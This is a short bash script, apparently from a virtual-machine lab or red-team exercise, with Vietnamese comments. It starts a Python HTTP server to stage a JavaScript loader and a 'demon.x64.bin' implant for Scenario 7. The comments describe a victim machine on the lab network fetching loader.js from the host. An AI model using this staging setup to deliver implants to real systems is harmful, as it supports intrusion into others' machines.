#!/bin/bash
# Staging server cho Scenario 7: loader.js + demon.x64.bin
# Chạy trong WSL:  bash /home/sup3rshy/s7stage/serve.sh
# Victim sẽ gọi:   http://192.168.100.1:8080/loader.js  (host adapter VMnet2 + portproxy 8080 -> WSL)
cd /home/sup3rshy/s7stage || exit 1
echo "serving $(pwd) on 0.0.0.0:8080"
exec python3 -m http.server 8080 --bind 0.0.0.0